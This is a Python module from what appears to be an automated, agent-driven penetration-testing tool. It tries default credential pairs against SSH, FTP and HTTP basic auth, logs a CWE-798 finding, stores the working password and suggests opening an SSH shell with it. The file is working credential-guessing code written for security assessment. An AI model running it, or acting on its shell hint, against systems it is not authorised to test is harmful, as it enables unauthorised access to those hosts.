"""default_creds_cascade — try N (user, pass) combos against a service.

Loads `data/default_creds.json` at import. Filters by service type
(ssh / ftp / http-basic), iterates combos, returns on first hit.
On hit: write Credential note + Finding (CWE-798).
SMB combos in the dataset are reserved for a future _try_smb helper.
"""
import json
import shlex
from importlib import resources
from typing import Any

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import EvidenceError, validate_finding
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import (
    CommandEvidence,
    Credential,
    Finding,
)

# Max chars of real probe output kept as evidence (audit-log readability).
_EVIDENCE_EXCERPT_MAX = 200

_DEFAULT_COMBOS: list[dict[str, Any]] = json.loads(
    resources.files("hellhound.data").joinpath("default_creds.json").read_text(encoding="utf-8")
)


def _try_ssh(ctx: StepContext, *, host: str, port: int, user: str, password: str) -> dict[str, Any] | None:
    cmd = (
        f"sshpass -p {shlex.quote(password)} "
        f"ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 -p {port} "
        f"{shlex.quote(user)}@{shlex.quote(host)} 'id'"
    )
    result = ctx.exec(cmd, timeout=15)
    if result.exit_code == 0 and "uid=" in (result.stdout or ""):
        return {
            "user": user, "password": password, "service": "ssh",
            "cmd": cmd, "output": result.stdout or "",
        }
    return None


def _try_ftp(ctx: StepContext, *, host: str, port: int, user: str, password: str) -> dict[str, Any] | None:
    cmd = (
        f"curl -sS --max-time 8 "
        f"-u {shlex.quote(user)}:{shlex.quote(password)} "
        f"ftp://{shlex.quote(host)}:{port}/"
    )
    result = ctx.exec(cmd, timeout=12)
    out = (result.stdout or "") + (result.stderr or "")
    if result.exit_code == 0 and "530" not in out and "Permission denied" not in out:
        return {
            "user": user, "password": password, "service": "ftp",
            "cmd": cmd, "output": out,
        }
    return None


def _try_http_basic(ctx: StepContext, *, host: str, port: int, user: str, password: str) -> dict[str, Any] | None:
    url = f"http://{host}:{port}/"
    cmd = (
        f"curl -sS -i --max-time 8 "
        f"-u {shlex.quote(user)}:{shlex.quote(password)} {shlex.quote(url)}"
    )
    result = ctx.exec(cmd, timeout=12)
    out = result.stdout or ""
    if "HTTP/1.1 200" in out or "HTTP/2 200" in out:
        return {
            "user": user, "password": password, "service": "http-basic",
            "cmd": cmd, "output": out,
        }
    return None


_TRY_FNS = {"ssh": _try_ssh, "ftp": _try_ftp, "http-basic": _try_http_basic}


@register_step(
    name="default_creds_cascade",
    description=(
        "Try ~30+ default (user, password) combos against a service "
        "(ssh|ftp|http-basic). Returns on first hit, writes a Credential + "
        "Finding (CWE-798). Args: target (host), service, port (default per service)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target": {"type": "string"},
            "service": {"type": "string", "enum": ["ssh", "ftp", "http-basic"]},
            "port": {"type": "integer"},
        },
        "required": ["target", "service"],
    },
    default_timeout_s=600,  # 30 combos x ~10s each
)
def step_default_creds_cascade(ctx: StepContext) -> StepResult:
    target = str(ctx.args.get("target", ""))
    service = str(ctx.args.get("service", ""))
    if not target or service not in _TRY_FNS:
        return StepResult(passed=False, message=f"target required + service in {list(_TRY_FNS)}")
    default_ports = {"ssh": 22, "ftp": 21, "http-basic": 80}
    port = int(ctx.args.get("port", default_ports[service]))
    try_fn = _TRY_FNS[service]

    combos = [c for c in _DEFAULT_COMBOS if service in c.get("services", [])]
    tried = 0
    for combo in combos:
        tried += 1
        cred = try_fn(ctx, host=target, port=port, user=combo["user"], password=combo["pass"])
        if cred is None:
            continue

        # Build the Finding (CWE-798 default credentials) from the REAL probe:
        # the command actually run and a truncated excerpt of its real output.
        # The login is not over HTTP for ssh/ftp, so the reproducible proof is
        # CommandEvidence (the probe + its captured output), not a fabricated
        # HTTP status. Validate before writing anything so a probe that somehow
        # produced no usable output degrades to "not confirmed" instead of a
        # rubber-stamped finding.
        try:
            finding = validate_finding(Finding(
                id=ctx.vault.next_finding_id(),
                title=f"Default credentials accepted on {service}",
                host=target, port=port,
                cvss=9.8, cwe="CWE-798",
                cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                status="confirmed",
                evidence=[CommandEvidence(
                    cmd=cred["cmd"],
                    output_excerpt=cred["output"].strip()[:_EVIDENCE_EXCERPT_MAX],
                )],
            ))
        except EvidenceError:
            # The probe matched but captured no reproducible output — do not
            # write a confirmed finding for it; move on to the next combo.
            continue

        # Write Credential note (the probe succeeded, so the cred is verified).
        cred_note = Credential(
            host=target, service=service, port=port,
            username=cred["user"], password=cred["password"],
            source="default-creds", verified=True,
        )
        cred_path = f"creds/{service}-{cred['user']}-default.md"
        ctx.vault.write_note(
            path=cred_path, model=cred_note,
            body=f"# Default credential for {service}\n\n`{cred['user']}:{cred['password']}` "
                 f"verified against {target}:{port}.\n",
        )

        # Write Finding
        ctx.vault.write_note(
            path=f"findings/{finding.id}-default-creds-{service}.md",
            model=finding, body=f"# {finding.title}\n\nSee `{cred_path}` for the credential.\n",
        )
        return StepResult(
            passed=True, finding_id=finding.id,
            message=f"hit on combo #{tried}: {cred['user']}:{cred['password']}",
            next_hint=f"use these creds via target_shell(spawn_via='ssh {cred['user']}@{target}')",
        )

    return StepResult(
        passed=False,
        message=f"no combo worked across {tried} {service}-applicable combos",
    )
